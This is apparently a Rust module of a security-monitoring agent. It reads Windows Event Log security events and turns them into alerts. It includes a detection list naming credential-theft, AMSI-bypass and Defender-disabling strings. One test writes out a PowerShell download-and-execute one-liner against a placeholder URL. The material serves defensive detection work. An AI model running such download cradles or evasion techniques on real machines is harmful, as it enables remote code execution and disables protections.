//! Security events on Windows, from the Event Log.
//!
//! Every few seconds `wevtutil` (part of Windows) is asked for the events of
//! interest newer than the last one seen, per log. That needs no extra software and
//! no unsafe code, and an event written while the agent was briefly stopped is
//! still picked up, because the position is kept in memory per log and restarted
//! from the newest event only when the agent starts.
//!
//! Reading the Security log needs administrator rights, so the service runs as
//! LocalSystem. What gets logged depends on the audit policy; Windows logs logins,
//! account changes and cleared logs by default.
#![cfg_attr(not(windows), allow(dead_code))]

use std::collections::BTreeMap;
use std::net::IpAddr;
use std::time::Duration;

use chrono::{DateTime, Utc};
use quick_xml::events::Event;
use siem_schema::{Action, Category, Outcome, Severity};
use tokio::process::Command;

use crate::event::AgentEvent;
use crate::queue::Queue;

/// The logs we read, and the event ids that matter in each.
const CHANNELS: &[(&str, &[u32])] = &[
    (
        "Security",
        &[
            4624, 4625, 4648, 4740, 4720, 4722, 4723, 4724, 4725, 4726, 4728, 4732, 4756, 1102, 4719, 4697,
            4698, 4699, 4702,
        ],
    ),
    ("System", &[7045, 104]),
    ("Microsoft-Windows-Windows Defender/Operational", &[1116, 1117, 5001]),
    ("Microsoft-Windows-PowerShell/Operational", &[4104]),
];
const POLL: Duration = Duration::from_secs(5);
const BATCH: u32 = 500;

/// One event, reduced to what we use.
#[derive(Debug, Default, Clone, PartialEq)]
pub struct WinEvent {
    pub id: u32,
    pub record: u64,
    pub channel: String,
    pub time: String,
    pub data: BTreeMap<String, String>,
}

impl WinEvent {
    fn get(&self, name: &str) -> &str {
        self.data.get(name).map_or("", String::as_str)
    }
}

pub async fn run(queue: Queue) {
    let mut positions: Vec<Option<u64>> = vec![None; CHANNELS.len()];
    let mut warned = vec![false; CHANNELS.len()];
    loop {
        for (index, (channel, ids)) in CHANNELS.iter().enumerate() {
            let (Some(position), Some(warned)) = (positions.get_mut(index), warned.get_mut(index)) else {
                continue;
            };
            match poll(channel, ids, position).await {
                Ok(events) => {
                    *warned = false;
                    events.iter().filter_map(interpret).for_each(|event| queue.push(event));
                }
                // A log that does not exist (no Defender, say) is reported once.
                Err(error) if !*warned => {
                    *warned = true;
                    tracing::warn!(channel, error = format!("{error:#}"), "cannot read this event log");
                }
                Err(_) => {}
            }
        }
        tokio::time::sleep(POLL).await;
    }
}

/// New events in `channel` after `position`. On the first call, only notes where
/// the log is: what happened before the agent started is not news.
async fn poll(channel: &str, ids: &[u32], position: &mut Option<u64>) -> anyhow::Result<Vec<WinEvent>> {
    let Some(after) = *position else {
        let newest = wevtutil(&["qe", channel, "/c:1", "/rd:true", "/f:xml"]).await?;
        *position = Some(parse(&newest).first().map_or(0, |e| e.record));
        return Ok(Vec::new());
    };
    let ids: Vec<String> = ids.iter().map(|id| format!("EventID={id}")).collect();
    let query = format!("*[System[({}) and EventRecordID>{after}]]", ids.join(" or "));
    let text =
        wevtutil(&["qe", channel, &format!("/q:{query}"), "/f:xml", "/rd:false", &format!("/c:{BATCH}")])
            .await?;
    let events = parse(&text);
    if let Some(last) = events.iter().map(|e| e.record).max() {
        *position = Some(last);
    }
    Ok(events)
}

async fn wevtutil(args: &[&str]) -> anyhow::Result<String> {
    let output = Command::new("wevtutil").args(args).kill_on_drop(true).output().await?;
    anyhow::ensure!(output.status.success(), "wevtutil: {}", decode(&output.stderr).trim());
    Ok(decode(&output.stdout))
}

/// wevtutil writes UTF-8, or UTF-16 in some setups; tell them apart by the zero
/// bytes that UTF-16 has in ASCII text.
fn decode(bytes: &[u8]) -> String {
    let zeros = bytes.iter().take(200).filter(|b| **b == 0).count();
    if zeros > 20 {
        let units: Vec<u16> = bytes
            .chunks_exact(2)
            .filter_map(|pair| match pair {
                [low, high] => Some(u16::from_le_bytes([*low, *high])),
                _ => None,
            })
            .collect();
        String::from_utf16_lossy(&units).trim_start_matches('\u{feff}').to_owned()
    } else {
        String::from_utf8_lossy(bytes).trim_start_matches('\u{feff}').to_owned()
    }
}

/// `<Event>` elements, one after the other. `EventData/Data` values are stored
/// under their `Name`; the children of `UserData` under their element names.
pub fn parse(xml: &str) -> Vec<WinEvent> {
    let mut reader = quick_xml::Reader::from_str(xml);
    reader.config_mut().trim_text(true);
    let mut events = Vec::new();
    let mut current: Option<WinEvent> = None;
    let mut path: Vec<String> = Vec::new();
    let mut data_name: Option<String> = None;
    let mut unnamed = 0;
    // The text of the element being read. `&amp;` and the like come as separate
    // pieces, so it is collected until the element ends.
    let mut text = String::new();
    loop {
        match reader.read_event() {
            Ok(Event::Start(element)) => {
                let name = element.local_name().as_ref().to_owned();
                if name == "Event" {
                    current = Some(WinEvent::default());
                    path.clear();
                    unnamed = 0;
                }
                if name == "Data" {
                    data_name = attribute(&element, "Name").or_else(|| {
                        unnamed += 1;
                        Some(format!("Data{unnamed}"))
                    });
                }
                text.clear();
                path.push(name);
            }
            Ok(Event::Empty(element)) => {
                if element.local_name().as_ref() == "TimeCreated"
                    && let Some(event) = current.as_mut()
                {
                    event.time = attribute(&element, "SystemTime").unwrap_or_default();
                }
            }
            Ok(Event::Text(piece)) => text.push_str(&piece),
            Ok(Event::CData(piece)) => text.push_str(&piece),
            Ok(Event::GeneralRef(reference)) => {
                let resolved = match &*reference {
                    "amp" => Some('&'),
                    "lt" => Some('<'),
                    "gt" => Some('>'),
                    "quot" => Some('"'),
                    "apos" => Some('\''),
                    _ => reference.resolve_char_ref().ok().flatten(),
                };
                text.extend(resolved);
            }
            Ok(Event::End(element)) => {
                if let Some(event) = current.as_mut() {
                    let value = std::mem::take(&mut text);
                    let top = path.last().map(String::as_str).unwrap_or_default();
                    let parent = path.len().checked_sub(2).and_then(|i| path.get(i)).map(String::as_str);
                    match (parent, top) {
                        (Some("System"), "EventID") => event.id = value.trim().parse().unwrap_or(0),
                        (Some("System"), "EventRecordID") => event.record = value.trim().parse().unwrap_or(0),
                        (Some("System"), "Channel") => event.channel = value,
                        (_, "Data") => {
                            if let Some(name) = data_name.take() {
                                event.data.insert(name, value);
                            }
                        }
                        // UserData/<Something>/<Field>
                        _ if path.len() >= 4 && path.iter().any(|p| p == "UserData") => {
                            event.data.insert(top.to_owned(), value);
                        }
                        _ => {}
                    }
                }
                path.pop();
                if element.local_name().as_ref() == "Event"
                    && let Some(event) = current.take()
                {
                    events.push(event);
                }
            }
            Ok(Event::Eof) | Err(_) => break,
            Ok(_) => {}
        }
    }
    events
}

fn attribute(element: &quick_xml::events::BytesStart<'_>, name: &str) -> Option<String> {
    element
        .attributes()
        .flatten()
        .find(|a| a.key.local_name().as_ref() == name)
        .and_then(|a| a.normalized_value(quick_xml::XmlVersion::Implicit1_0).ok().map(|v| v.into_owned()))
}

/// Groups that give administrator rights or remote access, by well-known SID, so
/// that they are recognised in every Windows language.
fn privileged_group(sid: &str) -> bool {
    const LOCAL: &[&str] =
        &["S-1-5-32-544", "S-1-5-32-548", "S-1-5-32-549", "S-1-5-32-551", "S-1-5-32-555", "S-1-5-32-578"];
    // Domain Admins, Schema Admins, Enterprise Admins
    const DOMAIN: &[&str] = &["-512", "-518", "-519"];
    LOCAL.contains(&sid) || (sid.starts_with("S-1-5-21-") && DOMAIN.iter().any(|rid| sid.ends_with(rid)))
}

fn logon_method(logon_type: &str) -> &'static str {
    match logon_type {
        "2" => "console",
        "3" => "network",
        "7" => "unlock",
        "8" => "network (clear text)",
        "10" => "remote desktop",
        "11" => "cached",
        _ => "other",
    }
}

/// Why a logon failed, from `SubStatus` (or `Status` when that says nothing).
fn failure_reason(status: &str, sub_status: &str) -> &'static str {
    let code = if sub_status.is_empty() || sub_status == "0x0" { status } else { sub_status };
    match code.to_ascii_lowercase().as_str() {
        "0xc000006a" => "wrong password",
        "0xc0000064" => "unknown user name",
        "0xc0000234" => "account locked",
        "0xc0000072" => "account disabled",
        "0xc000006f" => "outside allowed hours",
        "0xc0000070" => "not allowed from this computer",
        "0xc0000071" | "0xc0000224" => "password expired",
        "0xc0000193" => "account expired",
        "0xc000015b" => "logon type not allowed",
        _ => "",
    }
}

/// Accounts of Windows itself, whose logons are constant and meaningless.
fn system_account(user: &str) -> bool {
    user.is_empty()
        || user == "-"
        || user.ends_with('$')
        || ["SYSTEM", "LOCAL SERVICE", "NETWORK SERVICE", "ANONYMOUS LOGON"]
            .contains(&user.to_uppercase().as_str())
        || user.starts_with("DWM-")
        || user.starts_with("UMFD-")
}

fn ip(text: &str) -> Option<IpAddr> {
    text.trim_start_matches("::ffff:").parse::<IpAddr>().ok().filter(|ip| !ip.is_unspecified())
}

pub fn interpret(event: &WinEvent) -> Option<AgentEvent> {
    let user = event.get("TargetUserName");
    let actor = event.get("SubjectUserName");
    let mut out = match (event.channel.as_str(), event.id) {
        ("Security", 4624) => {
            let logon_type = event.get("LogonType");
            let source = ip(event.get("IpAddress"));
            // Service and batch logons, Windows' own accounts, and the machine talking
            // to itself are thousands of events a day that mean nothing.
            if system_account(user)
                || !["2", "3", "7", "10", "11"].contains(&logon_type)
                || (logon_type == "3" && source.is_none_or(|ip| ip.is_loopback()))
            {
                return None;
            }
            logon(Outcome::Success, user, source, event, "")
        }
        ("Security", 4625) => {
            let reason = failure_reason(event.get("Status"), event.get("SubStatus"));
            logon(Outcome::Failure, user, ip(event.get("IpAddress")), event, reason)
        }
        ("Security", 4648) => {
            // A logon with explicit credentials: runas, a scheduled task, or an
            // attacker moving sideways with a stolen account. Skip the machine's own.
            let target = event.get("TargetUserName");
            if system_account(actor) || system_account(target) || actor.eq_ignore_ascii_case(target) {
                return None;
            }
            let server = event.get("TargetServerName");
            let source = ip(event.get("IpAddress"));
            let to = if server.is_empty() || server == "localhost" {
                String::new()
            } else {
                format!(" on {server}")
            };
            let mut out = AgentEvent::new(
                Category::Authentication,
                "explicit_credentials_used",
                format!("{actor} used the credentials of {target}{to}"),
            )
            .field("user", target)
            .field("run_by", actor)
            .field("target_server", server);
            if let Some(ip) = source {
                out = out.field("src_ip", ip);
            }
            out.process = event.get("ProcessName").rsplit('\\').next().unwrap_or_default().to_owned();
            out.severity = Severity::Low;
            out
        }
        ("Security", 4740) => {
            let mut out = AgentEvent::new(
                Category::Authentication,
                "account_locked",
                format!("The account {user} was locked after too many wrong passwords"),
            )
            .field("user", user)
            .field("caller_computer", event.get("TargetDomainName"));
            (out.outcome, out.severity) = (Outcome::Failure, Severity::Medium);
            out
        }
        ("Security", 4720 | 4722 | 4725 | 4726 | 4723 | 4724) => {
            let (event_type, verb, severity) = match event.id {
                4720 => ("user_created", "created", Severity::Medium),
                4722 => ("user_enabled", "enabled", Severity::Low),
                4725 => ("user_disabled", "disabled", Severity::Low),
                4726 => ("user_deleted", "deleted", Severity::Low),
                4723 => ("password_changed", "given a new password by its owner", Severity::Low),
                _ => ("password_reset", "given a new password by an administrator", Severity::Low),
            };
            let mut out =
                AgentEvent::new(Category::Account, event_type, format!("The account {user} was {verb}"))
                    .field("user", user)
                    .field("changed_by", actor);
            out.severity = severity;
            out
        }
        ("Security", 4728 | 4732 | 4756) => {
            let group = user;
            // A DN like CN=Anna,OU=Staff,DC=lab,DC=local, or "-" for local accounts.
            let member_dn = event.get("MemberName");
            let member = member_dn
                .strip_prefix("CN=")
                .and_then(|rest| rest.split(',').next())
                .filter(|m| !m.is_empty())
                .unwrap_or_else(|| event.get("MemberSid"));
            let privileged = privileged_group(event.get("TargetSid"));
            let mut out = AgentEvent::new(
                Category::Account,
                "user_added_to_group",
                format!("{member} was added to the group {group} by {actor}"),
            )
            .field("user", member)
            .field("group", group)
            .field("privileged", privileged)
            .field("changed_by", actor);
            out.severity = if privileged { Severity::High } else { Severity::Low };
            out
        }
        ("Security", 1102) | ("System", 104) => {
            let log = if event.id == 1102 { "Security" } else { event.get("Channel") };
            let log = if log.is_empty() { "an event" } else { log };
            let mut out = AgentEvent::new(
                Category::System,
                "log_cleared",
                format!("The {log} log was cleared by {actor}"),
            )
            .field("user", actor)
            .field("log", log);
            out.severity = Severity::Critical;
            out
        }
        ("Security", 4719) => {
            let mut out = AgentEvent::new(
                Category::Configuration,
                "audit_policy_changed",
                format!("{actor} changed the audit policy"),
            )
            .field("user", actor)
            .field("category", event.get("CategoryId"))
            .field("change", event.get("AuditPolicyChanges"));
            out.severity = Severity::Medium;
            out
        }
        ("Security", 4697) | ("System", 7045) => {
            let name = event.get("ServiceName");
            let path = if event.id == 7045 { event.get("ImagePath") } else { event.get("ServiceFileName") };
            let mut out =
                AgentEvent::new(Category::System, "service_installed", format!("New service {name}: {path}"))
                    .field("name", name)
                    .field("path", path)
                    .field("account", event.get("AccountName"))
                    .field("user", actor);
            out.severity = Severity::Medium;
            out
        }
        ("Security", 4698 | 4699 | 4702) => {
            let name = event.get("TaskName");
            let (event_type, verb, severity) = match event.id {
                4698 => ("scheduled_task_created", "created", Severity::Medium),
                4699 => ("scheduled_task_deleted", "deleted", Severity::Low),
                _ => ("scheduled_task_updated", "updated", Severity::Low),
            };
            let mut out = AgentEvent::new(
                Category::System,
                event_type,
                format!("{actor} {verb} the scheduled task {name}"),
            )
            .field("name", name)
            .field("user", actor);
            out.severity = severity;
            out
        }
        (channel, 1116 | 1117) if channel.ends_with("Defender/Operational") => {
            let threat = event.get("Threat Name");
            let (event_type, message) = if event.id == 1116 {
                ("malware_detected", format!("Microsoft Defender found {threat} in {}", event.get("Path")))
            } else {
                let action = event.get("Action Name");
                ("malware_action_taken", format!("Microsoft Defender {action} for {threat}"))
            };
            let mut out = AgentEvent::new(Category::IntrusionDetection, event_type, message)
                .field("threat", threat)
                .field("path", event.get("Path"))
                .field("action_taken", event.get("Action Name"))
                .field("user", event.get("Detection User").rsplit('\\').next().unwrap_or_default());
            out.action = Action::Detected;
            out.severity = if event.id == 1116 { Severity::Critical } else { Severity::High };
            out
        }
        (channel, 5001) if channel.ends_with("Defender/Operational") => {
            let mut out = AgentEvent::new(
                Category::System,
                "security_tool_disabled",
                "Microsoft Defender real-time protection was turned off",
            )
            .field("tool", "Microsoft Defender");
            out.severity = Severity::High;
            out
        }
        (channel, 4104) if channel.ends_with("PowerShell/Operational") => {
            powershell(event.get("ScriptBlockText"))?
        }
        _ => return None,
    };
    if let Ok(time) = DateTime::parse_from_rfc3339(&event.time) {
        out.time = time.with_timezone(&Utc);
    }
    Some(out.field("event_id", event.id).field("record", event.record))
}

fn logon(outcome: Outcome, user: &str, source: Option<IpAddr>, event: &WinEvent, reason: &str) -> AgentEvent {
    let method = logon_method(event.get("LogonType"));
    let domain = event.get("TargetDomainName");
    let from = source.map(|ip| format!(" from {ip}")).unwrap_or_default();
    let (event_type, message) = match outcome {
        Outcome::Success => ("login_succeeded", format!("{user} logged in ({method}){from}")),
        _ => ("login_failed", format!("Failed {method} login as {user}{from}: {reason}")),
    };
    let mut out =
        AgentEvent::new(Category::Authentication, event_type, message.trim_end_matches(": ").to_owned())
            .field("user", user)
            .field("domain", domain)
            .field("method", method)
            .field("logon_type", event.get("LogonType"))
            .field("reason", reason)
            .field("workstation", event.get("WorkstationName"))
            .field("src_port", event.get("IpPort").trim_start_matches('-'));
    if let Some(ip) = source {
        out = out.field("src_ip", ip);
    }
    out.outcome = outcome;
    out.severity = match (outcome, method) {
        (Outcome::Failure, _) => Severity::Low,
        // A successful remote desktop login is worth seeing.
        (_, "remote desktop") => Severity::Low,
        _ => Severity::Info,
    };
    out
}

/// What attack tools tend to do. Strong signs count 2, weak ones 1; a script needs
/// 2 points, so an ordinary script with `-ExecutionPolicy Bypass` is not flagged.
const POWERSHELL_SIGNS: &[(&str, &str, u8)] = &[
    ("-encodedcommand", "encoded command", 2),
    ("frombase64string", "base64 decoding", 1),
    ("downloadstring(", "download into memory", 2),
    ("downloaddata(", "download into memory", 2),
    ("net.webclient", "web client", 1),
    ("invoke-expression", "runs text as code", 1),
    ("iex(", "runs text as code", 1),
    ("iex (", "runs text as code", 1),
    ("-windowstyle hidden", "hidden window", 1),
    ("-w hidden", "hidden window", 1),
    ("mimikatz", "Mimikatz", 2),
    ("sekurlsa::", "Mimikatz", 2),
    ("amsiutils", "AMSI bypass", 2),
    ("amsiinitfailed", "AMSI bypass", 2),
    ("add-mppreference -exclusion", "Defender exclusion", 2),
    ("set-mppreference -disable", "Defender switched off", 2),
    ("reflection.assembly]::load", "loads code in memory", 1),
    ("-executionpolicy bypass", "execution policy bypass", 1),
    ("invoke-webrequest", "web request", 1),
    ("start-bitstransfer", "BITS download", 1),
];

fn powershell(script: &str) -> Option<AgentEvent> {
    let lower = script.to_lowercase();
    let mut signs: Vec<&str> = Vec::new();
    let mut score = 0;
    for (needle, sign, points) in POWERSHELL_SIGNS {
        if lower.contains(needle) && !signs.contains(sign) {
            signs.push(sign);
            score += points;
        }
    }
    if score < 2 {
        return None;
    }
    let excerpt: String = script.chars().take(300).collect();
    let mut out = AgentEvent::new(
        Category::IntrusionDetection,
        "suspicious_powershell",
        format!("PowerShell ran a script with: {}", signs.join(", ")),
    )
    .field("indicator", signs.join(", "))
    .field("script", excerpt);
    (out.severity, out.action) = (Severity::High, Action::Detected);
    out.process = "powershell".to_owned();
    Some(out)
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::indexing_slicing)]
mod tests {
    use super::*;

    fn xml(channel: &str, id: u32, data: &[(&str, &str)]) -> String {
        let data: String = data.iter().map(|(n, v)| format!("<Data Name='{n}'>{v}</Data>")).collect();
        format!(
            "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>\
             <Provider Name='p'/><EventID>{id}</EventID><TimeCreated SystemTime='2026-12-15T10:00:00.1234567Z'/>\
             <EventRecordID>77</EventRecordID><Channel>{channel}</Channel><Computer>PC1</Computer></System>\
             <EventData>{data}</EventData></Event>"
        )
    }
    fn one(channel: &str, id: u32, data: &[(&str, &str)]) -> Option<AgentEvent> {
        let events = parse(&xml(channel, id, data));
        assert_eq!(events.len(), 1);
        interpret(&events[0])
    }
    fn get<'a>(event: &'a AgentEvent, name: &str) -> Option<&'a str> {
        event.fields.iter().find(|(n, _)| *n == name).map(|(_, v)| v.as_str())
    }

    #[test]
    fn parses_event_xml() {
        let text = format!(
            "{}{}",
            xml("Security", 4625, &[("TargetUserName", "a&amp;b")]),
            xml("System", 7045, &[])
        );
        let events = parse(&text);
        assert_eq!(events.len(), 2);
        assert_eq!((events[0].id, events[0].record, events[0].channel.as_str()), (4625, 77, "Security"));
        assert_eq!(events[0].time, "2026-12-15T10:00:00.1234567Z");
        assert_eq!(events[0].data["TargetUserName"], "a&b");
        assert_eq!(parse("<not xml"), []);
    }

    #[test]
    fn logons() {
        let failed = one(
            "Security",
            4625,
            &[
                ("TargetUserName", "Administrator"),
                ("LogonType", "10"),
                ("IpAddress", "203.0.113.9"),
                ("IpPort", "51000"),
                ("Status", "0xc000006d"),
                ("SubStatus", "0xc000006a"),
            ],
        )
        .unwrap();
        assert_eq!((failed.event_type, failed.outcome), ("login_failed", Outcome::Failure));
        assert_eq!(
            (get(&failed, "src_ip"), get(&failed, "reason")),
            (Some("203.0.113.9"), Some("wrong password"))
        );
        assert_eq!(get(&failed, "method"), Some("remote desktop"));
        assert_eq!(failed.time.to_rfc3339(), "2026-12-15T10:00:00.123456700+00:00");

        let rdp = [("TargetUserName", "anna"), ("LogonType", "10"), ("IpAddress", "10.0.0.9")];
        assert_eq!(one("Security", 4624, &rdp).unwrap().severity, Severity::Low);
        // Noise: services, machine accounts, local network logons.
        assert_eq!(one("Security", 4624, &[("TargetUserName", "SYSTEM"), ("LogonType", "5")]), None);
        assert_eq!(
            one(
                "Security",
                4624,
                &[("TargetUserName", "PC1$"), ("LogonType", "3"), ("IpAddress", "10.0.0.2")]
            ),
            None
        );
        assert_eq!(
            one(
                "Security",
                4624,
                &[("TargetUserName", "anna"), ("LogonType", "3"), ("IpAddress", "127.0.0.1")]
            ),
            None
        );
        assert_eq!(
            one("Security", 4624, &[("TargetUserName", "anna"), ("LogonType", "3"), ("IpAddress", "-")]),
            None
        );
    }

    #[test]
    fn account_changes() {
        let added = one(
            "Security",
            4732,
            &[
                ("MemberName", "-"),
                ("MemberSid", "S-1-5-21-1-2-3-1001"),
                ("TargetUserName", "Administratorer"),
                ("TargetSid", "S-1-5-32-544"),
                ("SubjectUserName", "eve"),
            ],
        )
        .unwrap();
        assert_eq!((added.event_type, get(&added, "privileged")), ("user_added_to_group", Some("true")));
        assert_eq!(get(&added, "user"), Some("S-1-5-21-1-2-3-1001"));
        let domain = one(
            "Security",
            4728,
            &[
                ("MemberName", "CN=Bob,OU=Staff,DC=lab,DC=local"),
                ("TargetUserName", "Domain Admins"),
                ("TargetSid", "S-1-5-21-9-9-9-512"),
            ],
        )
        .unwrap();
        assert_eq!((get(&domain, "user"), get(&domain, "privileged")), (Some("Bob"), Some("true")));
        let users = one("Security", 4732, &[("TargetSid", "S-1-5-32-545"), ("MemberSid", "S-1")]).unwrap();
        assert_eq!(get(&users, "privileged"), Some("false"));
        assert_eq!(
            one("Security", 4720, &[("TargetUserName", "backdoor")]).unwrap().event_type,
            "user_created"
        );
    }

    #[test]
    fn cleared_logs_services_and_defender() {
        let cleared = "<Event><System><EventID>1102</EventID><EventRecordID>5</EventRecordID><Channel>Security</Channel></System>\
                       <UserData><LogFileCleared xmlns='x'><SubjectUserName>eve</SubjectUserName></LogFileCleared></UserData></Event>";
        let event = interpret(&parse(cleared)[0]).unwrap();
        assert_eq!(
            (event.event_type, event.severity, get(&event, "user")),
            ("log_cleared", Severity::Critical, Some("eve"))
        );
        let service = one("System", 7045, &[("ServiceName", "evil"), ("ImagePath", "C:\\x.exe")]).unwrap();
        assert_eq!((service.event_type, get(&service, "name")), ("service_installed", Some("evil")));
        let defender = "Microsoft-Windows-Windows Defender/Operational";
        let malware =
            one(defender, 1116, &[("Threat Name", "Trojan:Win32/Test"), ("Detection User", "PC1\\anna")])
                .unwrap();
        assert_eq!(
            (get(&malware, "threat"), get(&malware, "user")),
            (Some("Trojan:Win32/Test"), Some("anna"))
        );
        assert_eq!(one(defender, 5001, &[]).unwrap().event_type, "security_tool_disabled");
        assert_eq!(one("Security", 9999, &[]), None);
    }

    #[test]
    fn powershell_needs_real_signs() {
        let ps = "Microsoft-Windows-PowerShell/Operational";
        let bad = one(
            ps,
            4104,
            &[("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x')")],
        )
        .unwrap();
        assert_eq!(bad.event_type, "suspicious_powershell");
        assert!(get(&bad, "indicator").unwrap().contains("download into memory"));
        assert_eq!(one(ps, 4104, &[("ScriptBlockText", "Get-ChildItem C:\\ | Sort-Object Length")]), None);
        assert_eq!(
            one(ps, 4104, &[("ScriptBlockText", "powershell -ExecutionPolicy Bypass -File build.ps1")]),
            None
        );
    }

    #[test]
    fn explicit_credentials_tasks_and_defender_action() {
        let runas = one(
            "Security",
            4648,
            &[
                ("SubjectUserName", "anna"),
                ("TargetUserName", "Administrator"),
                ("TargetServerName", "DC01"),
                ("ProcessName", "C:\\Windows\\System32\\runas.exe"),
                ("IpAddress", "10.0.0.9"),
            ],
        )
        .unwrap();
        assert_eq!((runas.event_type, get(&runas, "user")), ("explicit_credentials_used", Some("Administrator")));
        assert_eq!((get(&runas, "run_by"), runas.process.as_str()), (Some("anna"), "runas.exe"));
        // Noise: a service using its own account.
        assert_eq!(
            one("Security", 4648, &[("SubjectUserName", "anna"), ("TargetUserName", "anna")]),
            None
        );

        let deleted = one("Security", 4699, &[("TaskName", "\\Evil"), ("SubjectUserName", "eve")]).unwrap();
        assert_eq!((deleted.event_type, deleted.severity), ("scheduled_task_deleted", Severity::Low));
        assert_eq!(one("Security", 4702, &[("TaskName", "\\X")]).unwrap().event_type, "scheduled_task_updated");

        let defender = "Microsoft-Windows-Windows Defender/Operational";
        let acted = one(defender, 1117, &[("Threat Name", "Trojan:Win32/Test"), ("Action Name", "Quarantine")])
            .unwrap();
        assert_eq!((acted.event_type, acted.severity), ("malware_action_taken", Severity::High));
        assert_eq!(get(&acted, "action_taken"), Some("Quarantine"));
    }

    #[test]
    fn decodes_utf16_output() {
        let utf16: Vec<u8> = "\u{feff}<Event>hello world, this is a test of the decoder</Event>"
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        assert!(decode(&utf16).starts_with("<Event>"));
        assert_eq!(decode(b"<Event/>"), "<Event/>");
    }
}
